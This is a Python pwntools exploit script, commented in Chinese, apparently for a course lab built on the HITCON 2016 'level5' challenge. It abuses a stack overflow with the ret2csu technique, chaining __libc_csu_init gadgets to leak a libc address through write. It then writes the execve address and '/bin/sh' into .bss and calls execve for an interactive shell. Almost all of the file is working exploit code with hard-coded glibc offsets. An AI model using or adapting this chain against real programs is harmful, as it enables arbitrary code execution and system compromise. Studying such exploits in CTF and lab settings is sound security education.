#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2csu  (实验 2A 中高级 ROP 选做题, hitcon 2016 level5)

防护: NX enabled, 无 canary, 无 PIE, Partial RELRO (64-bit)。
漏洞: vulnerable_function() 用 read(0, buf, 512) 向 128 字节缓冲区读入, 存在栈溢出。
利用: 二进制极小, 找不到 pop rdi/pop rsi 等通用 gadget, 但保留了 __libc_csu_init,
      可借助它 (ret2csu) 设置 rdi/rsi/rdx 并调用任意函数指针 [r12+rbx*8]。流程:
        1) write(1, write_got, 8)      泄露 libc 基地址;
        2) read(0, bss, 16)            把 execve 地址与 "/bin/sh" 写入 bss;
        3) execve(bss+8, 0, 0)         获得 shell。

libc 偏移针对容器内 Debian bookworm 64 位 glibc 2.36:
    write  = 0xf8340
    execve = 0xd4ad0

用法:
    python3 exp.py          # 交互式 shell
    python3 exp.py "id"     # 自动化验证
"""
from pwn import *
import sys

context.log_level = 'error'
context.arch = 'amd64'

e = ELF('./level5')

main_addr = e.symbols['main']
write_got = e.got['write']
read_got  = e.got['read']
bss       = e.bss()

csu_front = 0x400600   # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]; ...
csu_end   = 0x40061a   # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret

# 容器 64 位 glibc 符号偏移 (Debian bookworm)
OFF_WRITE  = 0xf8340
OFF_EXECVE = 0xd4ad0

def csu(rbx, rbp, r12, r13, r14, r15, last):
    payload  = b'A' * 0x88              # 128 字节缓冲区 + 8 字节保存的 rbp
    payload += p64(csu_end) + p64(rbx) + p64(rbp) + p64(r12) \
             + p64(r13) + p64(r14) + p64(r15)
    payload += p64(csu_front)
    payload += b'A' * 0x38              # add rsp,0x8 + 6 次 pop 的填充
    payload += p64(last)
    return payload

sh = process('./level5')

# --- 第一次: write(1, write_got, 8) 泄露 libc, 返回 main ---
sh.recvuntil(b'Hello, World\n')
sh.send(csu(0, 1, write_got, 8, write_got, 1, main_addr))
write_addr = u64(sh.recv(8))
libc_base   = write_addr - OFF_WRITE
execve_addr = libc_base + OFF_EXECVE
log.success('libc_base   = ' + hex(libc_base))
log.success('execve_addr = ' + hex(execve_addr))

# --- 第二次: read(0, bss, 16) 把 execve 地址和 "/bin/sh" 写入 bss ---
# bss 布局: [execve_addr]["/bin/sh\x00"]
sh.recvuntil(b'Hello, World\n')
sh.send(csu(0, 1, read_got, 16, bss, 0, main_addr))
sh.send(p64(execve_addr) + b'/bin/sh\x00')

# --- 第三次: execve(bss+8, 0, 0) ---
sh.recvuntil(b'Hello, World\n')
sh.send(csu(0, 1, bss, 0, 0, bss + 8, main_addr))

if len(sys.argv) > 1:
    sh.sendline(sys.argv[1].encode())
    sh.sendline(b'echo __PWN_DONE__')
    print(sh.recvuntil(b'__PWN_DONE__', timeout=10).decode('latin-1', 'ignore'))
else:
    sh.interactive()
